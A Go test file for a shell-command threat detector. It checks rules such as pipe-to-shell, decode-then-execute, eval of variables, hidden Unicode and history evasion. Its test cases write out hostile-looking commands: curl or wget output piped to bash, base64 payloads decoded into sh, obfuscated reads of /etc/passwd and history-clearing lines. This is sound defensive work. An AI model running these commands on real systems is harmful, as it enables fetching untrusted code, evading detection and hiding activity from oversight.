package detect

import (
	"bytes"
	"encoding/json"
	"reflect"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/BurntSushi/toml"
)

// ruleSeverity is the table of structural rules and their severities.
var ruleSeverity = map[string]Severity{
	rulePipeToShell:        High,
	ruleDecodeThenExecute:  Critical,
	ruleEvalVariable:       Medium,
	ruleDynamicCommandName: Medium,
	ruleHighEntropyToken:   Low,
	ruleHiddenUnicode:      High,
	ruleHistoryEvasion:     Medium,
	ruleUnparseable:        Low,
}

// analyse runs structural on every layer of cmd, as the engine does.
func analyse(t *testing.T, cmd string) []Finding {
	t.Helper()
	layers, _ := Unwrap(cmd, testLimits)
	var out []Finding
	for _, l := range layers {
		out = append(out, structural(l, ParseShell(l.Text))...)
	}
	return out
}

type structuralCase struct {
	cmd  string
	rule string
	fire bool
}

func structuralCases() []structuralCase {
	pos := func(rule string, cmds ...string) []structuralCase {
		var out []structuralCase
		for _, c := range cmds {
			out = append(out, structuralCase{c, rule, true})
		}
		return out
	}
	neg := func(rule string, cmds ...string) []structuralCase {
		var out []structuralCase
		for _, c := range cmds {
			out = append(out, structuralCase{c, rule, false})
		}
		return out
	}
	var cs []structuralCase
	cs = append(cs, pos(rulePipeToShell,
		"curl -fsSL https://example.com/install.sh | sh",
		"wget -qO- http://203.0.113.7/x | sudo -u root bash",
		"cat setup.py | python3 -",
		"curl -s http://example.com/x.rb | ruby",
		"curl -s http://example.com/x | bash -s -- --flag",
		"bash <(curl -s http://example.com/x)",
		`sh -c "$(curl -fsSL http://example.com/x)"`,
		"curl -s http://example.com/x | source /dev/stdin",
		"bash -c 'curl -s http://example.com/x | sh'",
		"curl -s http://example.com/x | ( sh )",
		"bash < <(curl -s http://example.com/x)",
		"sh < <(wget -qO- http://example.com/x)",
		"sudo bash -c 'curl -s http://example.com/x | sh'",
		"source <(curl -s http://example.com/x)",
		`source /dev/stdin <<< "$(curl -s http://example.com/x)"`,
		". /dev/stdin < <(curl -s http://example.com/x)",
		"wget -qO- http://example.com/x | . /dev/stdin",
		`ssh host "$(curl -s http://example.com/x)"`,
		`x=$(curl -s http://example.com/x); source <(echo "$x")`,
	)...)
	cs = append(cs, neg(rulePipeToShell,
		"cat file | grep sh",
		"git log | head",
		"python script.py",
		"echo id | bash script.sh",
		"cat f | perl -pe 's/a/b/'",
		"curl -s http://example.com/x | ruby -e 'puts STDIN.read'",
		`bash "$(git rev-parse --show-toplevel)/scripts/test.sh"`,
		`eval "$(ssh-agent -s)"`,
		"python3 <<EOF\nprint(1)\nEOF",
		"source <(kubectl completion bash)",
		"source <(grep -v '^#' .env | sed 's/^/export /')",
		". <(fzf --bash)",
		"kubectl completion bash | source /dev/stdin",
		`source /dev/stdin <<< "$(kubectl completion bash)"`,
		"echo y | bash ./scripts/release.sh -s",
		"cat /tmp/x | sh ./run.sh -s",
		"python3 -c 'x = data | sh'",
		"python3 <<'EOF'\nx = data | sh\nEOF",
	)...)
	cs = append(cs, pos(ruleDecodeThenExecute,
		"echo "+b64(payload)+" | base64 -d | sh",
		"echo "+payloadHex+" | xxd -r -p | bash",
		"openssl enc -d -aes-256-cbc -k pw -in blob | sh",
		"cat x.gz | gunzip -c | sh",
		"curl -s http://example.com/x.gz | zcat | python3",
		`eval "$(echo `+b64(payload)+` | base64 -d)"`,
		`sh -c "$(echo `+b64(payload)+` | base64 -d)"`,
		`$(echo aWQ= | base64 -d)`,
		"bash <(echo "+b64(payload)+" | base64 -d)",
		"bash -c 'echo "+b64(payload)+" | base64 -d | sh'",
		"python3 <<EOF\n$(echo "+b64("print(1)")+" | base64 -d)\nEOF",
		"bash <<< \"$(echo "+payloadHex+" | xxd -r -p)\"",
		"bash < <(echo aWQ= | base64 -d)",
		`x=$(echo aWQgLWE= | base64 -d); eval "$x"`,
		`p=$(echo aWQgLWE= | base64 -d); bash -c "$p"`,
		`export x="$(echo aWQ= | base64 -d)"; $x`,
		`local y; y=$(echo aWQ= | base64 -d) && z="$y" && sh -c "$z"`,
		`read -r x < <(echo aWQ= | base64 -d); eval "$x"`,
		`read x <<< "$(echo aWQ= | base64 -d)"; eval "$x"`,
		`sudo sh -c "$(echo aWQ= | base64 -d)"`,
		`env FOO=1 sh -c "$(echo aWQ= | base64 -d)"`,
		`timeout 5 bash -c "$(echo aWQ= | base64 -d)"`,
		`find . -exec sh -c "$(echo aWQ= | base64 -d)" \;`,
		`find . -exec sh -c '$(echo aWQ= | base64 -d)' \;`,
		`$(echo aWQ= | base64 -d); )`,
		`bash <(echo aWQ= | base64 -d); )`,
		"echo NFSCA=== | base32 -d | sh",
		"echo aWQ= | basenc --base64 -d | sh",
		`x=$(echo aWQgLWE= | base64 -d); eval "$x"; )`,
		`export x=$(echo aWQ= | base64 -d); $x; )`,
		`ssh host "$(echo aWQ= | base64 -d)"`,
		`ssh -p 22 host uptime "$(echo aWQ= | base64 -d)"`,
		`docker exec -it c "$(echo aWQ= | base64 -d)"`,
		`kubectl exec pod -c app -- "$(echo aWQ= | base64 -d)"`,
		`source <(echo aWQ= | base64 -d)`,
		`chronic sh -c "$(echo aWQ= | base64 -d)"`,
		`coproc sh -c "$(echo aWQ= | base64 -d)"`,
		`function f { bash -c "$(echo aWQ= | base64 -d)"; }; f`,
	)...)
	cs = append(cs, neg(ruleDecodeThenExecute,
		"echo aGVsbG8gd29ybGQ= | base64 -d",
		"echo "+b64(payload)+" | base64 -d > payload.txt",
		"echo "+b64(payload)+" | base64 -d | grep sh",
		"sh -c 'echo "+b64(payload)+" | base64 -d'",
		"useradd -s /bin/bash -c \"Full Name\" bob",
		"grep -rn perl -e foo .",
		"useradd -s /bin/bash -c \"Full Name\" bob; echo aGVsbG8gd29ybGQ= | base64 -d",
		`grep -rn perl -e "$(echo Zm9vYmFy | base64 -d)" .`,
		`X="$(echo aWQ= | base64 -d)"; echo "$X"`,
		"echo aWQ= | base64 -d | sh script.sh",
		`x=$(echo aWQ= | base64 -d); x=hi; eval "$x"`,
		`x=$(echo aWQ= | base64 -d); echo "$x"`,
		`x=$(echo aWQ= | base64 -d) eval "$x"`,
		"echo NFSCA=== | base32 | sh",
		`docker exec c grep "$(echo aWQ= | base64 -d)" f`,
		`ssh host`,
	)...)
	cs = append(cs, pos(ruleEvalVariable,
		`eval "$cmd"`,
		"eval $x",
		`eval "${a}${b}"`,
		`builtin eval "echo $HOME"`,
	)...)
	cs = append(cs, neg(ruleEvalVariable,
		`eval "$(ssh-agent -s)"`,
		"eval 'echo hi'",
		"echo $HOME",
		`echo eval "$x"`,
	)...)
	cs = append(cs, pos(ruleDynamicCommandName,
		"$cmd arg",
		"${a}${b}",
		"c${x}rl http://example.com/x",
		"${PATH:0:1}bin${PATH:0:1}sh -c id",
		"cat${IFS}/etc/passwd",
		"/???/c?t /etc/passwd",
		"{cat,/etc/passwd}",
		"$(printf cu)rl http://example.com/x",
	)...)
	cs = append(cs, neg(ruleDynamicCommandName,
		"echo $HOME",
		`"$(go env GOPATH)/bin/golangci-lint" run`,
		`"$HOME/.local/bin/tool" --version`,
		`"c""url" http://example.com/x`,
		"ls -la",
		"[ -f go.mod ] && go build ./...",
		`eval "$(ssh-agent -s)"`,
		"eval $(minikube docker-env)",
		`eval "$(/opt/homebrew/bin/brew shellenv)"`,
		"eval $(opam env)",
		`"$(which python3)" -m venv .venv`,
	)...)
	cs = append(cs, pos(ruleHighEntropyToken,
		`curl -H "Authorization: Bearer `+randomBase64(3, 60)+`" https://api.example.com/v1`,
		"X="+randomBase64(4, 48),
		"echo "+randomBase64(5, 54)+" | base64 -d > key.bin",
	)...)
	cs = append(cs, neg(ruleHighEntropyToken,
		"git diff 3f786850e387550fdab836ed7e6dc881de23001b..e3b0c44298fc1c149afbf4c8996fb92427ae41e4",
		"git log 3f786850e387550fdab836ed7e6dc88..e3b0c44298fc1c149afbf4c8996fb92",
		"echo cf83e1357eefb8bdf1542850d66d8007d620e4050b5715dc83f4a921d36ce9ce47d0d13c5d85f2b0ff8318d2877eec2f63b931bd47417a81a538327af927da3e",
		"echo e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 > sum",
		"curl -fsSL https://raw.githubusercontent.com/segfaultpw/orangebox/main/scripts/install-orangebox.sh -o /tmp/install.sh",
		"go test ./internal/detect/... -run TestScansSurviveDeadlineAtEveryStep/candidates_and_tokenize",
		`git commit -m "修复了检测模块中的一个问题并且增加了更多的测试用例以确保正确性和稳定性以及性能和可维护性还有文档的完善"`,
		"echo "+strings.Repeat("ab", 64),
	)...)
	cs = append(cs, pos(ruleHiddenUnicode,
		"c\u200burl http://example.com/x",
		"cat /etc/pa\u202esswd",
		"\u0441url http://example.com/x",
		"ls /tmp/\u2066x",
		"echo hi > /tmp/\u03bfut.txt",
		"sudo r\u2060m -rf /tmp/x",
		"PATH=/tmp/\u200b:$PATH ls",
		"echo ${U:-/tmp/"+strings.Repeat("a", 130)+"/\u200bx}",
		"git commit -m 'fix \u202eevil'",
		"python3 -c 'open(\"/tmp/\u202ex.txt\")'",
	)...)
	cs = append(cs, neg(ruleHiddenUnicode,
		`echo "héllo wörld"`,
		"cat /home/\u0438\u0432\u0430\u043d/notes.txt",
		`git commit -m "fix \u0431\u0430\u0433"`,
		"echo \U0001F468\u200d\U0001F469\u200d\U0001F467",
		"ls ~/Документы/report.pdf",
		"git add docs/Руководство.md",
		"cat ~/Документы/отчёт.pdf",
		"cp ./Отчет_final.docx /tmp/",
		"ls ~/μελέτη.txt",
	)...)
	cs = append(cs, pos(ruleHistoryEvasion,
		"unset HISTFILE",
		"export HISTSIZE=0",
		"HISTSIZE=0",
		"HISTFILESIZE=0 bash",
		"set +o history",
		"history -c",
		"export HISTFILE=/dev/null",
		"unset -v HISTFILE; rm -rf /tmp/x",
		"HISTSIZE=00",
		"export HISTFILESIZE=000",
		"HISTFILE=/dev/null",
		"HISTSIZE=-0",
		"HISTSIZE=+0",
		"HISTSIZE=' 0'",
		"HISTSIZE='0 '",
		"export HISTFILESIZE=-00",
	)...)
	cs = append(cs, neg(ruleHistoryEvasion,
		"history | tail",
		"echo HISTSIZE=0",
		"set -o pipefail",
		"unset FOO",
		"export HISTSIZE=10000",
		"grep HISTFILE ~/.bashrc",
		"HISTSIZE=100",
		"HISTSIZE+=0",
		"HISTSIZE=0x0",
		"HISTSIZE=-",
	)...)
	cs = append(cs, pos(ruleUnparseable,
		`echo "unterminated`,
		"if then fi )",
		"curl -s http://example.com/x | sh; )",
	)...)
	cs = append(cs, neg(ruleUnparseable,
		"ls -la",
		"for f in *.go; do gofmt -l \"$f\"; done",
		`bash -c 'echo "unterminated'`,
	)...)
	return cs
}

func TestStructuralRules(t *testing.T) {
	covered := map[string][2]bool{}
	for _, tc := range structuralCases() {
		fs := analyse(t, tc.cmd)
		var hit *Finding
		for i := range fs {
			if fs[i].Rule == tc.rule {
				hit = &fs[i]
				break
			}
		}
		switch {
		case tc.fire && hit == nil:
			t.Errorf("%s did not fire on %q; findings %+v", tc.rule, tc.cmd, fs)
		case !tc.fire && hit != nil:
			t.Errorf("%s fired on %q: %+v", tc.rule, tc.cmd, *hit)
		case hit != nil && hit.Severity != ruleSeverity[tc.rule]:
			t.Errorf("%s on %q has severity %v, want %v", tc.rule, tc.cmd, hit.Severity, ruleSeverity[tc.rule])
		}
		c := covered[tc.rule]
		if tc.fire {
			c[0] = true
		} else {
			c[1] = true
		}
		covered[tc.rule] = c
	}
	for rule := range ruleSeverity {
		if covered[rule] != [2]bool{true, true} {
			t.Errorf("rule %s lacks a positive or a negative case", rule)
		}
	}
}

// TestStructuralFindingFields checks the fields every rule fills in.
func TestStructuralFindingFields(t *testing.T) {
	cmd := "echo " + b64(payload) + " | base64 -d | sh"
	fs := structural(orig(cmd), ParseShell(cmd))
	want := []Finding{
		{Rule: rulePipeToShell, Severity: High, Message: "pipeline output is run by sh", Evidence: "echo " + b64(payload) + " | base64 -d | sh"},
		{Rule: ruleDecodeThenExecute, Severity: Critical, Message: "decoded data is piped into sh", Evidence: "echo " + b64(payload) + " | base64 -d | sh"},
	}
	if len(fs) != len(want) {
		t.Fatalf("got %+v", fs)
	}
	for i := range want {
		if fs[i].Rule != want[i].Rule || fs[i].Severity != want[i].Severity || fs[i].Message != want[i].Message ||
			fs[i].Evidence != want[i].Evidence || fs[i].Layer != 0 || fs[i].Ref != 0 || fs[i].Related != nil {
			t.Fatalf("finding %d = %+v, want %+v", i, fs[i], want[i])
		}
	}

	deep := Layer{Depth: 3, Via: ViaBase64, Text: "$x"}
	fs = structural(deep, ParseShell(deep.Text))
	if len(fs) != 1 || fs[0].Rule != ruleDynamicCommandName || fs[0].Layer != 3 || fs[0].Evidence != "$x" {
		t.Fatalf("depth 3: %+v", fs)
	}
}

func TestStructuralFiresOncePerRule(t *testing.T) {
	cmd := "curl a | sh; curl b | bash; $x; $y"
	fs := structural(orig(cmd), ParseShell(cmd))
	if len(fs) != 2 || fs[0].Rule != rulePipeToShell || fs[0].Evidence != "curl a | sh" || fs[1].Rule != ruleDynamicCommandName {
		t.Fatalf("got %+v", fs)
	}
}

func TestStructuralSkipsShellRulesOnProgramText(t *testing.T) {
	text := "curl x | sh; eval $x; cat /tmp/\u0441url; X=" + randomBase64(4, 48) + " )"
	for _, lang := range []string{LangPython, LangPerl, LangNode} {
		for _, depth := range []int{0, 1} {
			fs := structural(Layer{Depth: depth, Via: ViaHeredoc, Text: text, Lang: lang}, ParseShell(text))
			if len(fs) != 2 || fs[0].Rule != ruleHiddenUnicode || fs[1].Rule != ruleHighEntropyToken {
				t.Fatalf("lang %s depth %d: %+v", lang, depth, fs)
			}
		}
	}
	rules := func(l Layer) []string {
		var out []string
		for _, f := range structural(l, ParseShell(l.Text)) {
			out = append(out, f.Rule)
		}
		return out
	}
	text = "curl x | sh; eval $x; cat /tmp/\u0441url; X=" + randomBase64(4, 48)
	for _, lang := range []string{LangShell, ""} {
		got := rules(Layer{Depth: 1, Via: ViaShC, Text: text, Lang: lang})
		if want := []string{rulePipeToShell, ruleEvalVariable, ruleHiddenUnicode, ruleHighEntropyToken}; !reflect.DeepEqual(got, want) {
			t.Fatalf("lang %q: %q, want %q", lang, got, want)
		}
	}
	fs := structural(Layer{Depth: 1, Via: ViaShC, Text: text, Lang: LangShell, Weak: true}, ParseShell(text))
	var got []string
	for _, f := range fs {
		got = append(got, f.Rule+"/"+f.Severity.String())
		if assertsExecution[f.Rule] != strings.HasSuffix(f.Message, weakSuffix) {
			t.Fatalf("weak finding %+v", f)
		}
	}
	if want := []string{"pipe-to-shell/medium", "eval-variable/medium", "hidden-unicode/high", "high-entropy-token/low"}; !reflect.DeepEqual(got, want) {
		t.Fatalf("weak: %q, want %q", got, want)
	}
}

// TestWeakRouteFindings: a script found in an argument of a program not
// known to run it still gets every shell rule, capped at medium; known
// runners keep full severity. Every weak case here is medium and every
// strong one above it.
func TestWeakRouteFindings(t *testing.T) {
	dec := `"$(echo aWQ= | base64 -d)"`
	pipe := "'echo aWQ= | base64 -d | sh'"
	fetch := "'curl -s http://example.com/x | bash'"
	for _, tc := range []struct {
		cmd  string
		rule string
		sev  Severity
	}{
		{"useradd -s /bin/bash -c " + dec + " bob", ruleDecodeThenExecute, Medium},
		{"useradd -s /bin/bash -c " + fetch + " bob", rulePipeToShell, Medium},
		{"useradd -s /bin/bash -c '$x' bob", ruleDynamicCommandName, Medium},
		{"useradd -s /bin/bash -c 'unset HISTFILE' bob", ruleHistoryEvasion, Medium},
		{"./run sh -c " + pipe, ruleDecodeThenExecute, Medium},
		{"mywrap bash -c " + fetch, rulePipeToShell, Medium},
		{"mywrap -x sh -c " + dec, ruleDecodeThenExecute, Medium},
		{"chronic sh -c " + dec, ruleDecodeThenExecute, Critical},
		{"torsocks sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"proxychains4 -q bash -c " + fetch, rulePipeToShell, High},
		{"proxychains bash -c " + fetch, rulePipeToShell, High},
		{"setpriv --reuid=1000 sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"ip netns exec ns1 sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"cgexec -g cpu:grp sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"gosu app sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"su-exec app sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"sshpass -p pw ssh host sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"faketime '2020-01-01' sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"systemd-inhibit sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"toybox sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"busybox sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"tmux new -d sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"tmux new-session -d -s x bash -c " + fetch, rulePipeToShell, High},
		{"screen -dm sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"xterm -e sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"coproc sh -c " + pipe, ruleDecodeThenExecute, Critical},
		{"function f { bash -c " + pipe + "; }; f", ruleDecodeThenExecute, Critical},
		{"find . -exec sh -c " + dec + ` \;`, ruleDecodeThenExecute, Critical},
		{"kubectl exec p -- sh -c " + pipe, ruleDecodeThenExecute, Critical},
	} {
		var hit *Finding
		fs := analyse(t, tc.cmd)
		for i := range fs {
			if fs[i].Rule == tc.rule && (hit == nil || fs[i].Severity > hit.Severity) {
				hit = &fs[i]
			}
		}
		switch {
		case hit == nil:
			t.Errorf("%s did not fire on %q: %+v", tc.rule, tc.cmd, fs)
		case hit.Severity != tc.sev:
			t.Errorf("%s on %q at %v, want %v: %+v", tc.rule, tc.cmd, hit.Severity, tc.sev, *hit)
		case (tc.sev == Medium) != strings.HasSuffix(hit.Message, weakSuffix):
			t.Errorf("%s on %q message %q", tc.rule, tc.cmd, hit.Message)
		}
	}
	for _, cmd := range []string{`useradd -s /bin/bash -c "Full Name" bob`, "grep -rn perl -e foo .", "kubectl exec p -- grep -rn perl -e 'system(1)' ."} {
		if fs := analyse(t, cmd); len(fs) != 0 {
			t.Errorf("%q: %+v", cmd, fs)
		}
	}
}

func TestUnparseableOnlyOnLayerZero(t *testing.T) {
	text := `echo "unterminated`
	for _, l := range []Layer{{Depth: 1, Via: ViaBase64, Text: text}, {Depth: 2, Via: ViaShC, Text: text}} {
		if fs := structural(l, ParseShell(text)); len(fs) != 0 {
			t.Fatalf("depth %d: %+v", l.Depth, fs)
		}
	}
	if fs := structural(orig(text), ParseShell(text)); len(fs) != 1 || fs[0].Rule != ruleUnparseable || fs[0].Evidence != text {
		t.Fatalf("layer 0: %+v", fs)
	}
}

func TestEvidenceIsCapped(t *testing.T) {
	long := strings.Repeat("a", 199) + "é" + strings.Repeat("b", 100)
	if got := evidence(long); got != strings.Repeat("a", 199) {
		t.Fatalf("evidence = %q", got)
	}
	four := strings.Repeat("a", 197) + "\U0001F600" + "z"
	if got := evidence(four); got != strings.Repeat("a", 197) {
		t.Fatalf("evidence = %q", got)
	}
	exact := strings.Repeat("a", 196) + "\U0001F600" + "z"
	if got := evidence(exact); got != strings.Repeat("a", 196)+"\U0001F600" {
		t.Fatalf("evidence = %q", got)
	}
	junk := strings.Repeat("\x80", 300)
	if got := evidence(junk); len(got) != maxEvidence {
		t.Fatalf("evidence of junk is %d bytes", len(got))
	}
	if got := evidence("short"); got != "short" {
		t.Fatalf("evidence = %q", got)
	}

	cmd := "eval \"$x\" " + strings.Repeat("é", 300) + " | sh"
	for _, f := range structural(orig(cmd), ParseShell(cmd)) {
		if len(f.Evidence) > maxEvidence || !utf8.ValidString(f.Evidence) {
			t.Fatalf("%s evidence is %d bytes, valid %v", f.Rule, len(f.Evidence), utf8.ValidString(f.Evidence))
		}
	}
}

func TestSeverityText(t *testing.T) {
	for i, name := range []string{"info", "low", "medium", "high", "critical"} {
		s := Severity(i)
		if s.String() != name {
			t.Fatalf("Severity(%d).String() = %q", i, s.String())
		}
		got, err := ParseSeverity(name)
		if err != nil || got != s {
			t.Fatalf("ParseSeverity(%q) = %v, %v", name, got, err)
		}
	}
	for _, bad := range []string{"", "High", "severe", " low"} {
		if _, err := ParseSeverity(bad); err == nil {
			t.Fatalf("ParseSeverity(%q) accepted", bad)
		}
	}
	if s := Severity(9).String(); s != "severity(9)" {
		t.Fatalf("Severity(9).String() = %q", s)
	}
	if _, err := Severity(-1).MarshalText(); err == nil {
		t.Fatal("MarshalText accepted -1")
	}
}

func TestSeverityJSON(t *testing.T) {
	f := Finding{Rule: rulePipeToShell, Severity: High, Message: "m", Layer: 1, Evidence: "e", Ref: 7}
	b, err := json.Marshal(f)
	if err != nil {
		t.Fatal(err)
	}
	want := `{"rule":"pipe-to-shell","severity":"high","message":"m","layer":1,"evidence":"e","ref":7}`
	if string(b) != want {
		t.Fatalf("json = %s\nwant  %s", b, want)
	}
	var back Finding
	if err := json.Unmarshal(b, &back); err != nil || back.Severity != High || back.Ref != 7 {
		t.Fatalf("round trip = %+v, %v", back, err)
	}
	f.Related = []uint64{3, 4}
	if b, _ := json.Marshal(f); !bytes.Contains(b, []byte(`"related":[3,4]`)) {
		t.Fatalf("json = %s", b)
	}
	if err := json.Unmarshal([]byte(`{"severity":"urgent"}`), &back); err == nil {
		t.Fatal("unknown severity accepted")
	}
	if _, err := json.Marshal(Finding{Severity: Severity(12)}); err == nil {
		t.Fatal("invalid severity marshalled")
	}
}

func TestSeverityTOML(t *testing.T) {
	var v struct {
		Severity Severity `toml:"severity"`
	}
	if _, err := toml.Decode(`severity = "critical"`, &v); err != nil || v.Severity != Critical {
		t.Fatalf("decode = %v, %v", v.Severity, err)
	}
	var buf bytes.Buffer
	v.Severity = Medium
	if err := toml.NewEncoder(&buf).Encode(v); err != nil {
		t.Fatal(err)
	}
	if got := strings.TrimSpace(buf.String()); got != `severity = "medium"` {
		t.Fatalf("encode = %q", got)
	}
	if _, err := toml.Decode(`severity = "loud"`, &v); err == nil {
		t.Fatal("unknown severity accepted")
	}
}

// checkFindings asserts what must hold for the findings of any input on
// layer 0.
func checkFindings(t *testing.T, fs []Finding) {
	t.Helper()
	seen := map[string]bool{}
	for _, f := range fs {
		sev, ok := ruleSeverity[f.Rule]
		if !ok || f.Severity != sev {
			t.Fatalf("finding %+v: unknown rule or wrong severity", f)
		}
		if seen[f.Rule] {
			t.Fatalf("rule %s fired twice", f.Rule)
		}
		seen[f.Rule] = true
		if f.Layer != 0 || f.Ref != 0 || f.Related != nil || f.Message == "" {
			t.Fatalf("finding %+v", f)
		}
		if len(f.Evidence) > maxEvidence {
			t.Fatalf("evidence of %d bytes", len(f.Evidence))
		}
	}
}

func FuzzParseShellAndStructural(f *testing.F) {
	for _, s := range seeds() {
		f.Add(s)
	}
	for _, c := range structuralCases() {
		f.Add(c.cmd)
	}
	for _, s := range hostileShell(4 << 10) {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, src string) {
		start := time.Now()
		// parseTree, not ParseShell: the recover in ParseShell would hide
		// panics in the code that builds the Script.
		if s, ok := parseTree(src, newRun(DefaultLimits())); ok {
			checkFindings(t, structural(orig(src), s))
		}
		checkFindings(t, structural(orig(src), tokenScript(src, newRun(DefaultLimits()))))
		s := ParseShell(src)
		checkFindings(t, structural(orig(src), s))
		if took := time.Since(start); took > time.Second {
			t.Fatalf("took %v on %d bytes", took, len(src))
		}
	})
}
